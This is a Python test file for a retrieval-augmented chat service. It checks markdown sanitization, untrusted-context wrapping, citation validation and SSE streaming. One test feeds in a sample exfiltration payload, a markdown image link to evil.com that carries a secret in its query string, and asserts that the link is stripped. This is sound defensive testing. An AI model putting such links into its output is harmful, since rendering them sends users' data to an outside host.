# Copyright (c) 2026 Dilip Sahu. All Rights Reserved.
# Proprietary and confidential. Unauthorized copying, modification,
# or distribution of this file, via any medium, is strictly prohibited.

"""Step 4 verification: query rewrite, prompt-injection defense, SSE streaming, citation validation."""

import json
import uuid
from collections.abc import AsyncIterator
import httpx
from httpx import ASGITransport
import pytest

from app.db.models import Chunk, Document, DocumentVersion, Tenant
from app.db.session import create_engine_and_sessionmaker
from app.main import app
from app.services.chat import (
    build_rag_messages,
    sanitize_markdown,
    validate_citations,
)
from app.services.providers.base import EmbeddingProvider, LLMProvider
from app.services.providers.embedding import get_embedding_provider
from app.services.providers.llm import get_llm_provider
from app.services.retrieval import RetrievedChunk


class FakeStreamLLM(LLMProvider):
    """Deterministic streaming LLM for testing SSE and citation validation."""

    async def generate(
        self, messages: list[dict[str, str]], *, model=None, temperature=0.2, max_tokens=1024
    ) -> str:
        return "APAC Q3 revenue growth in 2026"

    async def stream(
        self, messages: list[dict[str, str]], *, model=None, temperature=0.2, max_tokens=1024
    ) -> AsyncIterator[str]:
        tokens = ["APAC ", "grew 24% ", "[chunk_0] ", "[chunk_99]."]
        for tok in tokens:
            yield tok

    async def extract_image_text(self, image_bytes: bytes, mime_type="image/png", prompt="") -> str:
        return ""


class FakeQueryEmbedder(EmbeddingProvider):
    async def embed_texts(self, texts: list[str], *, task: str = "retrieval.query") -> list[list[float]]:
        return [[0.03] * 1024 for _ in texts]


def test_markdown_sanitization_and_citation_validation() -> None:
    """Verify exfiltration markdown stripping and server-side citation filtering."""
    dirty = "See ![exfil](https://evil.com/leak?s=secret) and [click here](https://evil.com)."
    clean = sanitize_markdown(dirty)
    assert "https://evil.com" not in clean
    assert "[image removed]" in clean
    assert "click here" in clean

    chunks = [
        RetrievedChunk(
            chunk_id="c0",
            document_id="d0",
            document_version_id="v0",
            document_title="Q3 Report",
            filename="q3.pdf",
            page_number=2,
            bbox=None,
            content="Revenue grew 24%.",
            rrf_score=0.5,
        )
    ]
    msgs = build_rag_messages("What was growth?", chunks)
    assert "<untrusted_context>" in msgs[-1]["content"]
    assert "</untrusted_context>" in msgs[-1]["content"]

    cits = validate_citations("Growth was 24% [chunk_0] and [chunk_99].", chunks)
    assert len(cits) == 1
    assert cits[0]["label"] == "chunk_0"
    assert cits[0]["page_number"] == 2


@pytest.mark.asyncio
async def test_sse_streaming_chat_and_persistence() -> None:
    """Verify SSE token streaming, server-side citation validation, and DB persistence."""
    engine, session_factory = create_engine_and_sessionmaker()

    async with session_factory() as session:
        tenant = Tenant(name="Stream Tenant", slug=f"stream-{uuid.uuid4().hex[:8]}")
        session.add(tenant)
        await session.flush()
        tenant_id = tenant.id

        doc = Document(
            tenant_id=tenant_id,
            title="Q3 Financial Report",
            filename="q3.pdf",
            mime_type="application/pdf",
        )
        session.add(doc)
        await session.flush()

        ver = DocumentVersion(
            document_id=doc.id,
            tenant_id=tenant_id,
            version_number=1,
            content_hash=uuid.uuid4().hex + "a" * 32,
            storage_key=f"{tenant_id}/{doc.id}/v1/q3.pdf",
            file_size_bytes=500,
            status="indexed",
        )
        session.add(ver)
        await session.flush()
        doc.active_version_id = ver.id

        session.add(
            Chunk(
                tenant_id=tenant_id,
                document_id=doc.id,
                document_version_id=ver.id,
                chunk_index=0,
                content="APAC Q3 revenue grew by 24 percent.",
                content_hash="9" * 64,
                page_number=1,
                embedding=[0.03] * 1024,
            )
        )
        await session.commit()

    app.dependency_overrides[get_llm_provider] = lambda: FakeStreamLLM()
    app.dependency_overrides[get_embedding_provider] = lambda: FakeQueryEmbedder()

    try:
        transport = ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://test") as client:
            async with client.stream(
                "POST",
                "/api/chat/stream",
                headers={"X-Tenant-ID": str(tenant_id)},
                json={"query": "How did APAC perform?"},
            ) as resp:
                assert resp.status_code == 200
                raw_body = (await resp.aread()).decode("utf-8")

            assert "event: status" in raw_body
            assert "event: token" in raw_body
            assert "event: citations" in raw_body
            assert "event: done" in raw_body

            # Extract citations payload and verify [chunk_99] was stripped server-side
            for block in raw_body.split("\n\n"):
                if block.startswith("event: citations"):
                    data_line = block.split("data: ", 1)[1]
                    cits = json.loads(data_line)["citations"]
                    assert len(cits) == 1
                    assert cits[0]["label"] == "chunk_0"
                elif block.startswith("event: done"):
                    done_data = json.loads(block.split("data: ", 1)[1])
                    convo_id = done_data["conversation_id"]

            # Verify conversation history endpoint
            hist_res = await client.get(
                f"/api/chat/conversations/{convo_id}/messages",
                headers={"X-Tenant-ID": str(tenant_id)},
            )
            assert hist_res.status_code == 200
            msgs = hist_res.json()
            assert len(msgs) == 2
            assert msgs[0]["role"] == "user"
            assert msgs[1]["role"] == "assistant"
            assert msgs[1]["status"] == "completed"
    finally:
        app.dependency_overrides.clear()
        async with session_factory() as session:
            t = await session.get(Tenant, tenant_id)
            if t:
                await session.delete(t)
                await session.commit()
        await engine.dispose()
